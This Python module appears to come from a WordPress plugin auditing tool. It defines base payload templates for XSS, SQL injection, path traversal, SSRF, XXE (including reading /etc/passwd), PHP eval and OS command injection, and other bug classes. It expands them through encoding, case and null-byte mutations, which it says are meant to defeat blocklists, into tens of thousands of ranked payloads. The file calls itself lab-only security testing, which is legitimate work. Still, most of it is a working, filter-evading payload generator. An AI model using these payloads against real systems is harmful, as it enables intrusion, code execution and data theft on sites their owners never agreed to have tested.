"""mutations.py — mutation engine: tens of thousands of tactics (spec #10).

Idea: a small set of base payload templates per bug class (CWE) is
expanded by pure mutation operators (encoding, case, separators,
numeric shifts, ...) and by ordered pairs of operators. Everything
is a generator — the full set is never held in memory at once.

Safety: payloads are STRINGS only. This module never sends anything,
never touches a lab, never runs a tool. The runner (massprobe.py)
decides what actually gets sent, lab-only, one curl per probe.

All comments in simple English (project rule for this module).
Python 3.8+ stdlib only.
"""

import hashlib
import itertools
import math
import re
import urllib.parse

from .canaries import suffix_canaries_in_text

# Default run budget for tactics (spec #11): the CLI exposes this as
# --tactics N / --tactics max and a `tactics_budget` settings key.
# 50,000 sits in the middle of the 10,000–181,731 range.
DEFAULT_TACTICS_BUDGET = 50000

# Tactic counts are a RANGE, not a cap: the engine supports
# 10,000–181,731 tactics (the true total of the tactic space:
# 84 templates x 12 operators, single/pair/triple chains).
# There is no hard cap at 10k anywhere in this module.
MIN_TACTICS_RANGE = 10000
MAX_TACTICS_RANGE = 181731

# ---------------------------------------------------------------------------
# Base tactics: bug class -> list of payload templates.
# Placeholders: {param} = parameter name, {value} = injected value.
# ---------------------------------------------------------------------------

BASE_TACTICS = {
    # CWE-79: reflected / stored cross-site scripting.
    "xss": [
        "<script>alert('{value}')</script>",
        "\"><img src=x onerror=alert('{value}')>",
        "<svg onload=alert('{value}')>",
        "javascript:alert('{value}')",
        "<a href=\"javascript:alert('{value}')\">x</a>",
        "{param}=<script>alert('{value}')</script>",
    ],
    # CWE-89: SQL injection (read-only probes, no DROP/DELETE/UPDATE).
    "sqli": [
        "' OR '1'='1",
        "{value}' OR '1'='1' -- ",
        "' AND SLEEP(1) -- ",
        "{value} UNION SELECT {value},2,3 -- ",
        "' OR {value}={value} -- ",
        "{param}={value}' AND '1'='1",
    ],
    # CWE-22: path traversal / local file inclusion.
    "lfi": [
        "../../../../{value}",
        "....//....//....//{value}",
        "/{value}",
        "php://filter/convert.base64-encode/resource={value}",
        "{param}=../../../../{value}",
        "..%2f..%2f..%2f{value}",
    ],
    # CWE-918: SSRF. Lab-only targets: localhost / closed ports only.
    # Never point at real cloud metadata (169.254.169.254).
    "ssrf": [
        "http://{value}/WP-AUDIT-CANARY-SSRF",
        "{param}=http://{value}/x",
        "http://localhost:9/WP-AUDIT-CANARY-SSRF",
        "http://127.0.0.1:8080/WP-AUDIT-CANARY-SSRF",
        "http://[::1]/WP-AUDIT-CANARY-SSRF",
    ],
    # CWE-862/863: IDOR / broken access control (object id tampering).
    "idor": [
        "{param}={value}",
        "user_id={value}",
        "post_id={value}",
        "role=administrator",
        "id={value}",
    ],
    # CWE-352: cross-site request forgery (missing nonce).
    "csrf": [
        "{param}={value}",
        "action=delete&{param}={value}",
        "action=update&{param}={value}&_wpnonce=",
        "action=save&{param}={value}",
    ],
    # CWE-434: unrestricted file upload.
    "file-upload": [
        "{value}.php.jpg",
        "{value}.php",
        "{value}.svg",
        "<svg onload=alert('{value}')></svg>",
        "{value}.phtml",
        "{value}.php%00.jpg",
    ],
    # CWE-94: server-side template injection.
    "ssti": [
        "{{ {value} }}",
        "${{value}}",
        "#{ {value} }",
        "<% {value} %>",
    ],
    # CWE-611: XML external entity (lab-local files only).
    "xxe": [
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY xxe \"{value}\">]><r>&xxe;</r>",
        "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">",
        "<r>{value}</r>",
        "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY % pe SYSTEM \"http://127.0.0.1:9/{value}\"> %pe;]><r/>",
    ],
    # CWE-78: OS command injection (lab-only, harmless commands).
    # CWE-94 / CWE-95: remote code execution. The first five are OS
    # shell separators ({value} is the command, "id" by default). The
    # rest are PHP code-injection payloads for eval() /
    # create_function() / assert() sinks: the sink executes the input
    # as PHP code, so the payload IS PHP -- break out of the
    # surrounding string (or run in direct code context) and echo the
    # RCE canary. Every PHP template carries WP-AUDIT-CANARY-RCE
    # verbatim: marker_for_tactic (binder.py) looks for that canary
    # in the payload, so the probe's marker check keys on it.
    # PHP function names are case-insensitive, so case_flip mutants
    # stay valid -- that is what defeats naive function blocklists.
    # The assert() template is legacy only: PHP 8 no longer evaluates
    # assert() strings, so it fires on PHP 7 labs at most.
    "rce": [
        "; {value}",
        "| {value}",
        "&& {value}",
        "`{value}`",
        "{param}={value};echo WP-AUDIT-CANARY-RCE",
        # --- PHP eval payloads: single-quote breakout ---
        "'; echo WP-AUDIT-CANARY-RCE; //",
        "'; system('echo WP-AUDIT-CANARY-RCE'); //",
        "'; echo shell_exec('echo WP-AUDIT-CANARY-RCE'); //",
        "'; passthru('echo WP-AUDIT-CANARY-RCE'); //",
        "'; $f='system'; $f('echo WP-AUDIT-CANARY-RCE'); //",
        "'; ('sys'.'tem')('echo WP-AUDIT-CANARY-RCE'); //",
        "'; echo `echo WP-AUDIT-CANARY-RCE`; //",
        "'; assert('echo WP-AUDIT-CANARY-RCE'); //",
        # --- PHP eval payloads: double-quote breakout ---
        '"; echo WP-AUDIT-CANARY-RCE; //',
        '"; system(\'echo WP-AUDIT-CANARY-RCE\'); //',
        # --- PHP eval payloads: direct code context ---
        "echo 'WP-AUDIT-CANARY-RCE';",
        "system('echo WP-AUDIT-CANARY-RCE');",
    ],
    # CWE-601: open redirect.
    "open-redirect": [
        "https://{value}",
        "//{value}",
        "/\\{value}",
        "{param}=https://{value}",
    ],
    # CWE-200: information disclosure (private objects).
    "info-disclosure": [
        "{param}={value}",
        "?rest_route=/wp/v2/posts/{value}",
        "author={value}",
        "?p={value}&preview=true",
    ],
    # CWE-287: authentication bypass.
    "auth-bypass": [
        "{param}={value}",
        "{value}' OR '1'='1",
        "role=administrator",
        "password[]=",
        "{param}[]={value}",
    ],
    # CWE-840: business logic flaws (price / quantity / coupon).
    "business-logic": [
        "{param}={value}&quantity=-1",
        "price=0&{param}={value}",
        "amount={value}&amount={value}",
        "coupon=FREE&{param}={value}",
    ],
    # CWE-444: cache poisoning (host header / reflected input in cache).
    "cache-poisoning": [
        "/{value}?xss=<script>alert(1)</script>",
        "{param}=<script>alert('{value}')</script>",
        "X-Forwarded-Host: {value}.example.com",
        "/{value}.css",
    ],
}

# Default injected value per bug class (lab-safe dummy values).
DEFAULT_BASE_VALUE = {
    "xss": "WP-AUDIT-CANARY-XSS",
    "sqli": "1",
    "lfi": "etc/passwd",
    "ssrf": "127.0.0.1",
    "idor": "2",
    "csrf": "1",
    "file-upload": "shell",
    "ssti": "7*7",
    "xxe": "WP-AUDIT-CANARY-XXE",
    "rce": "id",
    "open-redirect": "example.com",
    "info-disclosure": "1",
    "auth-bypass": "admin",
    "business-logic": "1",
    "cache-poisoning": "test",
}

# Default parameter name used when a template has a {param} slot.
DEFAULT_PARAM = "q"

# ---------------------------------------------------------------------------
# Mutation operators. Each is a pure function: payload -> list of variants.
# Returning [] means "this operator does not apply to this payload".
# param_name_variants is the exception: it takes a PARAMETER NAME.
# ---------------------------------------------------------------------------


def case_flip(payload):
    """Upper / lower / swapcase variants of the payload."""
    out = []
    for variant in (payload.upper(), payload.lower(), payload.swapcase()):
        if variant != payload and variant not in out:
            out.append(variant)
    return out


def url_encode_single(payload):
    """Percent-encode the payload once (two `safe` flavours)."""
    out = []
    for safe in ("", "/"):
        variant = urllib.parse.quote(payload, safe=safe)
        if variant != payload and variant not in out:
            out.append(variant)
    return out


def url_encode_double(payload):
    """Percent-encode the payload twice (% -> %25)."""
    variant = urllib.parse.quote(
        urllib.parse.quote(payload, safe=""), safe="")
    return [variant] if variant != payload else []


_OVERLONG = {
    "<": "%c0%bc", ">": "%c0%be", "/": "%c0%af", ".": "%c0%2e",
    "'": "%c0%a7", '"': "%c0%a2", " ": "%c0%a0",
}


def unicode_overlong(payload):
    """Replace one char at a time with its overlong UTF-8 encoding."""
    out = []
    for char, encoded in _OVERLONG.items():
        if char in payload:
            variant = payload.replace(char, encoded)
            if variant not in out:
                out.append(variant)
    return out


def null_byte(payload):
    """Append a null byte, literal and percent-encoded."""
    return [payload + "%00", payload + "\x00"]


_WHITESPACE = ["\t", "\n", "%0a", "%09", "/**/"]


def whitespace_variants(payload):
    """Replace spaces with tab / newline / encoded / comment whitespace."""
    if " " not in payload:
        return []
    return [payload.replace(" ", ws) for ws in _WHITESPACE]


_SEPARATORS = [",", ";", "|", "&", ":"]


def separator_variants(payload):
    """Swap one separator char for each other separator char."""
    out = []
    for old in _SEPARATORS:
        if old in payload:
            for new in _SEPARATORS:
                if new != old:
                    variant = payload.replace(old, new)
                    if variant not in out:
                        out.append(variant)
    return out


def numeric_shifts(payload):
    """Shift the first integer in the payload: +1, -1, 0, 999999."""
    match = re.search(r"\d+", payload)
    if not match:
        return []
    number = int(match.group(0))
    out = []
    for value in (number + 1, number - 1, 0, 999999):
        if value < 0:
            continue
        variant = (payload[:match.start()] + str(value)
                   + payload[match.end():])
        if variant not in out:
            out.append(variant)
    return out


def param_name_variants(param_name):
    """Variants of a PARAMETER NAME (not a payload): case, plural,
    underscore prefix, array suffix, numbered suffix."""
    out = []
    for variant in (param_name.upper(), param_name.capitalize(),
                    param_name + "s", "_" + param_name,
                    param_name + "[]", param_name + "2"):
        if variant != param_name and variant not in out:
            out.append(variant)
    return out


def order_permutations(payload):
    """Permute comma- or ampersand-separated parts (max 6 variants)."""
    for sep in (",", "&"):
        if sep in payload:
            parts = payload.split(sep)
            if 1 < len(parts) <= 4:
                out = []
                seen = set()
                for perm in itertools.permutations(parts):
                    variant = sep.join(perm)
                    if variant != payload and variant not in seen:
                        seen.add(variant)
                        out.append(variant)
                        if len(out) >= 6:
                            break
                return out
    return []


def quote_variants(payload):
    """Swap quote chars (' <-> \" <-> `) and wrap the payload in quotes."""
    out = []
    if "'" in payload:
        out.append(payload.replace("'", '"'))
        out.append(payload.replace("'", "`"))
    if '"' in payload:
        out.append(payload.replace('"', "'"))
    out.append("'" + payload + "'")
    out.append('"' + payload + '"')
    return [v for v in out if v != payload]


def comment_injection(payload):
    """Append SQL comment tokens, or turn spaces into /**/ comments."""
    out = [payload + "--", payload + "#", payload + "/* */",
           payload.replace(" ", "/**/")]
    return [v for v in out if v != payload]


# Name -> operator function. param_name_variants takes a param name,
# every other operator takes a payload string.
MUTATION_OPERATORS = {
    "case_flip": case_flip,
    "url_encode_single": url_encode_single,
    "url_encode_double": url_encode_double,
    "unicode_overlong": unicode_overlong,
    "null_byte": null_byte,
    "whitespace_variants": whitespace_variants,
    "separator_variants": separator_variants,
    "numeric_shifts": numeric_shifts,
    "param_name_variants": param_name_variants,
    "order_permutations": order_permutations,
    "quote_variants": quote_variants,
    "comment_injection": comment_injection,
}

# Operators used for ordered two-step chains (pair mutations).
# url_encode_double is left out of pairs: double-encoding twice is
# noise, and it is already covered as a single operator.
PAIR_OPERATORS = [
    "case_flip",
    "url_encode_single",
    "unicode_overlong",
    "null_byte",
    "whitespace_variants",
    "separator_variants",
    "quote_variants",
    "comment_injection",
]


def _payload_hash(payload):
    """Stable dedup key for a payload string."""
    return hashlib.sha256(payload.encode("utf-8", "replace")).hexdigest()


def _variants_for_template(template, param, base_value):
    """All unique variants of ONE base template.

    Returns a list of (payload, mutations-chain) with no duplicate
    payload inside this template. Order is deterministic:
    base, param-name variants, single-operator variants, then ordered
    operator pairs. The generator and the counter both use this one
    function, so the count is always exact.
    """
    base = template.replace("{param}", param).replace("{value}", base_value)
    variants = []
    seen = set()

    def add(payload, chain):
        digest = _payload_hash(payload)
        if digest not in seen:
            seen.add(digest)
            variants.append((payload, list(chain)))

    add(base, [])
    # Param-name variants apply to the unmutated template only.
    for pname in param_name_variants(param):
        add(template.replace("{param}", pname).replace("{value}", base_value),
            ["param_name_variants"])
    # Single-operator variants.
    for name, func in MUTATION_OPERATORS.items():
        if name == "param_name_variants":
            continue
        for variant in func(base):
            add(variant, [name])
    # Ordered pairs: op1 then op2 (same op twice is allowed).
    for name1 in PAIR_OPERATORS:
        func1 = MUTATION_OPERATORS[name1]
        for name2 in PAIR_OPERATORS:
            func2 = MUTATION_OPERATORS[name2]
            for middle in func1(base):
                for variant in func2(middle):
                    add(variant, [name1, name2])
    # Ordered triples: op1 then op2 then op3 (spec #11 scale — the
    # depth-3 chains are what lift the library from ~13k to the
    # 10,000–181,731 tactic range; they stream last by score, so a
    # small budget never pays the noise cost of deep chains).
    for name1 in PAIR_OPERATORS:
        func1 = MUTATION_OPERATORS[name1]
        for name2 in PAIR_OPERATORS:
            func2 = MUTATION_OPERATORS[name2]
            for name3 in PAIR_OPERATORS:
                func3 = MUTATION_OPERATORS[name3]
                for middle1 in func1(base):
                    for middle2 in func2(middle1):
                        for variant in func3(middle2):
                            add(variant, [name1, name2, name3])
    return variants


def generate_tactics(bug_class, base_value=None, limit=None,
                     plugin_type="general", history=None,
                     canary_suffix=None):
    """Yield tactic dicts for a bug class (or "all" classes).

    Each tactic: {id, bug_class, base_template, payload, mutations,
    score}. The same payload is never yielded twice (dedup by SHA-256
    hash across templates of the same run). Generator-based: tens of
    thousands of tactics without holding them all in memory.
    ``limit`` caps the total number yielded (None = no cap — there is
    NO hard cap at 10k; the supported range is 10,000–181,731).
    ``plugin_type`` / ``history`` feed score_tactic() so scores match
    the audit being run. ``canary_suffix`` (e.g. AMP-A1B2C3D4) is
    appended to every WP-AUDIT-CANARY-* marker in the template and
    the base value BEFORE mutation, so all mutants carry the
    suffixed marker; None keeps the fixed class markers (backward
    compatible — same tactics, same counts). Raises ValueError for
    an unknown bug class.
    """
    if bug_class == "all":
        classes = sorted(BASE_TACTICS)
    elif bug_class in BASE_TACTICS:
        classes = [bug_class]
    else:
        raise ValueError("unknown bug_class %r (known: %s)"
                         % (bug_class, ", ".join(sorted(BASE_TACTICS))))
    yielded = 0
    for cls in classes:
        value = (base_value if base_value is not None
                 else DEFAULT_BASE_VALUE.get(cls, "test"))
        value = suffix_canaries_in_text(value, canary_suffix)
        seen = set()
        index = 0
        for template_index, template in enumerate(BASE_TACTICS[cls]):
            effective = suffix_canaries_in_text(template, canary_suffix)
            for payload, chain in _variants_for_template(
                    effective, DEFAULT_PARAM, value):
                digest = _payload_hash(payload)
                if digest in seen:
                    continue
                seen.add(digest)
                tactic = {
                    "id": "%s-%02d-%05d" % (cls, template_index, index),
                    "bug_class": cls,
                    "base_template": template,
                    "payload": payload,
                    "mutations": chain,
                }
                tactic["score"] = score_tactic(tactic, plugin_type, history)
                yield tactic
                index += 1
                yielded += 1
                if limit is not None and yielded >= limit:
                    return


def count_tactics(bug_class):
    """Exact number of unique tactics for a bug class (or "all").

    Computed from the same enumeration the generator uses, but only
    payload hashes are kept — never the full tactic list. Exact, not
    an estimate: it equals len(list(generate_tactics(bug_class))).
    Raises ValueError for an unknown bug class.
    """
    if bug_class == "all":
        return sum(count_tactics(cls) for cls in BASE_TACTICS)
    if bug_class not in BASE_TACTICS:
        raise ValueError("unknown bug_class %r (known: %s)"
                         % (bug_class, ", ".join(sorted(BASE_TACTICS))))
    value = DEFAULT_BASE_VALUE.get(bug_class, "test")
    seen = set()
    for template in BASE_TACTICS[bug_class]:
        for payload, _chain in _variants_for_template(
                template, DEFAULT_PARAM, value):
            seen.add(_payload_hash(payload))
    return len(seen)


# ---------------------------------------------------------------------------
# Scoring: which tactics to try first for a given plugin type.
# ---------------------------------------------------------------------------

# Base score per bug class (0..1): how often the class pays off in WP.
CLASS_BASE_SCORE = {
    "xss": 0.55, "sqli": 0.60, "lfi": 0.60, "ssrf": 0.55, "idor": 0.60,
    "csrf": 0.45, "file-upload": 0.60, "ssti": 0.55, "xxe": 0.50,
    "rce": 0.80, "open-redirect": 0.40, "info-disclosure": 0.50,
    "auth-bypass": 0.70, "business-logic": 0.55, "cache-poisoning": 0.50,
}

# Plugin type -> bug class -> extra score. Matches the attack matrix:
# form plugins are XSS/SQLi country, galleries are file-handling
# country, ecommerce is business-logic country, and so on.
PLUGIN_TYPE_BOOSTS = {
    "form": {"xss": 0.20, "sqli": 0.20, "csrf": 0.10,
             "file-upload": 0.10, "idor": 0.05},
    "gallery": {"file-upload": 0.20, "xss": 0.15, "lfi": 0.15,
                "ssti": 0.05},
    "media": {"file-upload": 0.20, "xss": 0.15, "lfi": 0.10,
              "xxe": 0.10},
    "ecommerce": {"business-logic": 0.25, "idor": 0.15,
                  "auth-bypass": 0.10, "csrf": 0.10, "sqli": 0.05},
    "seo": {"xss": 0.20, "info-disclosure": 0.15, "idor": 0.10},
    "cache": {"cache-poisoning": 0.25, "info-disclosure": 0.10,
              "ssrf": 0.10},
    "lms": {"idor": 0.20, "info-disclosure": 0.15,
            "auth-bypass": 0.10, "business-logic": 0.05},
    "membership": {"idor": 0.20, "auth-bypass": 0.15,
                   "business-logic": 0.10},
    "security": {"auth-bypass": 0.15, "csrf": 0.10, "xss": 0.05},
    "forum": {"xss": 0.20, "idor": 0.10, "csrf": 0.10},
    "accessibility": {"idor": 0.10, "xss": 0.15},
    "advertising": {"idor": 0.10, "ssrf": 0.05, "xss": 0.15},
    "affiliate": {"business-logic": 0.10, "idor": 0.15, "xss": 0.05},
    "ai": {"idor": 0.10, "rce": 0.05, "ssrf": 0.20, "xss": 0.10},
    "antispam": {"auth-bypass": 0.15, "xss": 0.05},
    "api": {"auth-bypass": 0.15, "idor": 0.20, "info-disclosure": 0.10},
    "auctions": {"business-logic": 0.25, "csrf": 0.05, "idor": 0.15},
    "auth": {"auth-bypass": 0.25, "csrf": 0.10, "xss": 0.05},
    "automation": {"auth-bypass": 0.10, "idor": 0.10, "rce": 0.05, "ssrf": 0.15},
    "booking": {"business-logic": 0.15, "csrf": 0.05, "idor": 0.20},
    "comments": {"csrf": 0.10, "idor": 0.05, "xss": 0.20},
    "community": {"auth-bypass": 0.10, "idor": 0.20, "xss": 0.15},
    "content-types": {"auth-bypass": 0.05, "idor": 0.15, "xss": 0.10},
    "crm": {"idor": 0.20, "info-disclosure": 0.15, "xss": 0.05},
    "custom-fields": {"idor": 0.10, "sqli": 0.05, "xss": 0.15},
    "dev-tools": {"auth-bypass": 0.05, "idor": 0.10, "info-disclosure": 0.20},
    "directory-listings": {"idor": 0.15, "info-disclosure": 0.10, "xss": 0.15},
    "donations": {"business-logic": 0.20, "idor": 0.15, "xss": 0.05},
    "downloads": {"idor": 0.15, "info-disclosure": 0.10, "xss": 0.05},
    "events": {"business-logic": 0.10, "idor": 0.15, "xss": 0.10},
    "file-manager": {"idor": 0.10, "lfi": 0.20, "rce": 0.05},
    "image-optimization": {"file-upload": 0.15, "lfi": 0.05, "ssrf": 0.15, "xss": 0.10},
    "import-export": {"csrf": 0.05, "file-upload": 0.15, "idor": 0.10, "xxe": 0.15},
    "invoicing": {"business-logic": 0.05, "idor": 0.20, "info-disclosure": 0.15},
    "jobs": {"idor": 0.15, "info-disclosure": 0.10, "xss": 0.10},
    "knowledge-base": {"idor": 0.10, "info-disclosure": 0.05, "xss": 0.15},
    "live-chat": {"idor": 0.10, "ssrf": 0.05, "xss": 0.20},
    "maintenance": {"auth-bypass": 0.15, "xss": 0.05},
    "maps": {"idor": 0.05, "ssrf": 0.15, "xss": 0.15},
    "marketplace": {"auth-bypass": 0.05, "business-logic": 0.20, "idor": 0.20},
    "multisite": {"auth-bypass": 0.15, "idor": 0.20},
    "newsletter": {"csrf": 0.05, "idor": 0.10, "xss": 0.15},
    "payment-gateway": {"auth-bypass": 0.15, "business-logic": 0.20, "idor": 0.05},
    "performance": {"cache-poisoning": 0.20, "info-disclosure": 0.10, "ssrf": 0.05},
    "podcast": {"file-upload": 0.05, "idor": 0.10, "ssrf": 0.10, "xss": 0.10},
    "polls-surveys": {"business-logic": 0.20, "idor": 0.10, "xss": 0.10},
    "popup": {"csrf": 0.05, "idor": 0.05, "xss": 0.20},
    "privacy": {"idor": 0.10, "info-disclosure": 0.15, "xss": 0.05},
    "project-management": {"idor": 0.20, "info-disclosure": 0.10, "xss": 0.05},
    "push": {"auth-bypass": 0.05, "idor": 0.10, "xss": 0.10},
    "reviews": {"csrf": 0.05, "idor": 0.10, "xss": 0.20},
    "search": {"info-disclosure": 0.15, "sqli": 0.20, "xss": 0.05},
    "shipping": {"business-logic": 0.20, "idor": 0.10},
    "slider": {"file-upload": 0.05, "idor": 0.10, "xss": 0.15},
    "sms": {"auth-bypass": 0.10, "idor": 0.10, "ssrf": 0.05},
    "subscriptions": {"auth-bypass": 0.05, "business-logic": 0.25, "idor": 0.15},
    "support": {"idor": 0.20, "info-disclosure": 0.10, "xss": 0.10},
    "tables": {"idor": 0.10, "sqli": 0.10, "xss": 0.15},
    "testimonials": {"idor": 0.05, "xss": 0.20},
    "theme-blog": {"idor": 0.05, "xss": 0.20},
    "theme-builder-base": {"idor": 0.05, "xss": 0.15},
    "theme-business": {"csrf": 0.05, "idor": 0.10, "xss": 0.15},
    "theme-community": {"auth-bypass": 0.05, "idor": 0.20, "xss": 0.15},
    "theme-directory": {"idor": 0.20, "info-disclosure": 0.10, "xss": 0.05},
    "theme-ecommerce": {"business-logic": 0.20, "idor": 0.15, "xss": 0.05},
    "theme-education": {"idor": 0.20, "info-disclosure": 0.10, "xss": 0.05},
    "theme-entertainment": {"idor": 0.05, "ssrf": 0.15, "xss": 0.15},
    "theme-events": {"business-logic": 0.10, "idor": 0.15, "xss": 0.10},
    "theme-food": {"csrf": 0.10, "idor": 0.05, "xss": 0.15},
    "theme-landing": {"csrf": 0.10, "idor": 0.05, "xss": 0.15},
    "theme-minimal": {"idor": 0.05, "xss": 0.10},
    "theme-multipurpose": {"file-upload": 0.10, "xss": 0.15, "xxe": 0.05},
    "theme-news": {"idor": 0.05, "info-disclosure": 0.10, "xss": 0.20},
    "theme-nonprofit": {"business-logic": 0.15, "idor": 0.10, "xss": 0.10},
    "theme-other": {},
    "theme-personal": {"idor": 0.05, "xss": 0.15},
    "theme-photography": {"file-upload": 0.10, "idor": 0.05, "xss": 0.15},
    "theme-portfolio": {"idor": 0.10, "xss": 0.20},
    "translation": {"cache-poisoning": 0.05, "idor": 0.10, "xss": 0.10},
    "user-profiles": {"idor": 0.20, "info-disclosure": 0.10, "xss": 0.10},
    "utilities": {"idor": 0.05, "ssrf": 0.10, "xss": 0.15},
    "video": {"idor": 0.05, "ssrf": 0.15, "xss": 0.15},
    "general": {},
}


def _history_count(history, bug_class):
    """How many past confirmed findings of this class are in `history`.

    history may be: a dict {bug_class: count}, a list of bug-class
    strings, or a list of finding dicts with a bug_class/kind/class key.
    Unknown shapes count as 0 — never crash on history data.
    """
    if history is None:
        return 0
    if isinstance(history, dict):
        try:
            return int(history.get(bug_class, 0) or 0)
        except (TypeError, ValueError):
            return 0
    if isinstance(history, (list, tuple)):
        count = 0
        for item in history:
            if isinstance(item, str) and item == bug_class:
                count += 1
            elif isinstance(item, dict):
                for key in ("bug_class", "kind", "class"):
                    if item.get(key) == bug_class:
                        count += 1
                        break
        return count
    return 0


def score_tactic(tactic, plugin_type, history=None):
    """Score a tactic (float 0.05..1.0): class base + plugin-type boost
    + history boost (past confirmed findings of the same class for
    this slug: +0.15 each, capped at +0.45)."""
    bug_class = (tactic or {}).get("bug_class", "")
    score = CLASS_BASE_SCORE.get(bug_class, 0.50)
    boosts = PLUGIN_TYPE_BOOSTS.get(str(plugin_type or "general"), {})
    score += boosts.get(bug_class, 0.0)
    score += min(0.15 * _history_count(history, bug_class), 0.45)
    return round(max(0.05, min(1.0, score)), 3)


def order_tactics(tactics, plugin_type, history=None):
    """Return tactics sorted by score desc (stable: ties keep the
    original order). Each returned dict is a copy with a fresh score."""
    scored = []
    for index, tactic in enumerate(tactics or []):
        copy = dict(tactic)
        copy["score"] = score_tactic(copy, plugin_type, history)
        scored.append((index, copy))
    scored.sort(key=lambda pair: (-pair[1]["score"], pair[0]))
    return [copy for _index, copy in scored]


# ---------------------------------------------------------------------------
# Bloom filter: probabilistic dedup at scale (spec #11).
# ---------------------------------------------------------------------------

class BloomFilter:
    """Small Bloom filter for dedup when a run holds tens of thousands
    of payloads and an exact hash set would waste RAM on a low-resource machine.

    Sizing: m bits and k hash functions from the classic formulas for
    the requested capacity and error rate. Membership is probabilistic:
    `x in filter` can say True for an item never added (false
    positive, rate ~ error_rate) but never says False for an added
    item. A false positive only drops a duplicate-looking payload —
    it never creates a wrong finding. Use add() + `in` together.
    """

    def __init__(self, capacity=50000, error_rate=0.01):
        if capacity <= 0:
            raise ValueError("capacity must be > 0, got %r" % (capacity,))
        if not 0 < error_rate < 1:
            raise ValueError("error_rate must be between 0 and 1, got %r"
                             % (error_rate,))
        self.capacity = capacity
        self.error_rate = error_rate
        # m = -n ln(p) / (ln 2)^2 ; k = (m/n) ln 2
        bits = -capacity * math.log(error_rate) / (math.log(2) ** 2)
        self.num_bits = max(8, int(bits))
        self.num_hashes = max(1, int(round(
            (self.num_bits / capacity) * math.log(2))))
        self._bytes = bytearray((self.num_bits + 7) // 8)
        self.count = 0  # items added (may exceed capacity; rate degrades)

    def _positions(self, item):
        """k bit positions for an item (double hashing on SHA-256)."""
        data = str(item).encode("utf-8", "replace")
        first = int.from_bytes(
            hashlib.sha256(b"bloom1:" + data).digest()[:8], "big")
        second = int.from_bytes(
            hashlib.sha256(b"bloom2:" + data).digest()[:8], "big")
        second |= 1  # keep the step odd so all k positions differ
        for i in range(self.num_hashes):
            yield (first + i * second) % self.num_bits

    def add(self, item):
        """Add an item to the filter."""
        for pos in self._positions(item):
            self._bytes[pos // 8] |= 1 << (pos % 8)
        self.count += 1

    def __contains__(self, item):
        """True when the item MIGHT be present (false positives
        possible); False means definitely absent."""
        for pos in self._positions(item):
            if not (self._bytes[pos // 8] >> (pos % 8)) & 1:
                return False
        return True

    def estimated_false_positive_rate(self):
        """Current estimated false-positive rate from the fill level."""
        if self.num_bits == 0:
            return 1.0
        fill = 1 - math.exp(
            -self.num_hashes * self.count / self.num_bits)
        return fill ** self.num_hashes

    def __len__(self):
        return self.count


# Dedup strategy for the streaming generator (spec #11):
# - budget <= 10,000 -> exact hash set (cheap, zero false positives).
# - budget > 10,000 -> Bloom filter (bounded RAM on a low-resource machine; a rare
#   false positive only skips a duplicate-looking payload).
EXACT_DEDUP_MAX = 10000


def generate_stream(bug_classes, budget=None, plugin_type="general",
                    history=None, canary_suffix=None):
    """Stream tactics one at a time, ordered by score — NEVER
    materialising all tactics in memory (spec #11).

    ``bug_classes``: one class, "all", or a list of classes.
    ``budget``: max tactics to yield (None = DEFAULT_TACTICS_BUDGET
    = 50000; the supported range is 10,000–181,731 — no hard cap at
    10k, and a budget above the available total simply exhausts the
    library). ``canary_suffix`` is passed to generate_tactics (see
    there): it suffixes every WP-AUDIT-CANARY-* marker in the
    streamed tactics. Ordering by score works without materialising because a
    tactic's score depends only on its bug class: classes are visited
    highest-score first, and tactics stream in generation order
    inside each class. Dedup across classes uses an exact hash set
    for budgets <= 10,000 and a Bloom filter above that (see
    EXACT_DEDUP_MAX). This is a generator function: calling it
    returns a generator and runs nothing until iterated.
    """
    if budget is None:
        budget = DEFAULT_TACTICS_BUDGET
    if budget <= 0:
        raise ValueError("budget must be > 0, got %r" % (budget,))
    if isinstance(bug_classes, str):
        classes = (sorted(BASE_TACTICS) if bug_classes == "all"
                   else [bug_classes])
    else:
        classes = list(bug_classes or [])
    for cls in classes:
        if cls not in BASE_TACTICS:
            raise ValueError("unknown bug_class %r (known: %s)"
                             % (cls, ", ".join(sorted(BASE_TACTICS))))
    # Highest-score class first (stable: ties keep alphabetical order).
    classes.sort(key=lambda cls: (
        -score_tactic({"bug_class": cls}, plugin_type, history), cls))
    if budget <= EXACT_DEDUP_MAX:
        seen = set()

        def _is_dup(payload):
            digest = _payload_hash(payload)
            if digest in seen:
                return True
            seen.add(digest)
            return False
    else:
        bloom = BloomFilter(capacity=budget)

        def _is_dup(payload):
            digest = _payload_hash(payload)
            if digest in bloom:
                return True
            bloom.add(digest)
            return False
    yielded = 0
    for cls in classes:
        if yielded >= budget:
            break
        remaining = budget - yielded
        for tactic in generate_tactics(
                cls, limit=remaining, plugin_type=plugin_type,
                history=history, canary_suffix=canary_suffix):
            if _is_dup(tactic["payload"]):
                continue
            yield tactic
            yielded += 1
            if yielded >= budget:
                break


if __name__ == "__main__":
    for cls in sorted(BASE_TACTICS):
        print("%-16s %5d tactics" % (cls, count_tactics(cls)))
    print("%-16s %5d tactics" % ("ALL", count_tactics("all")))
    print("default tactics budget: %d (range %d-%d)"
          % (DEFAULT_TACTICS_BUDGET, MIN_TACTICS_RANGE, MAX_TACTICS_RANGE))
    stream = generate_stream("all", budget=50, plugin_type="form")
    print("stream is a generator:", hasattr(stream, "__next__"))
    first = [t["bug_class"] for t in stream]
    print("first 50 streamed, classes in score order:",
          sorted(set(first)))
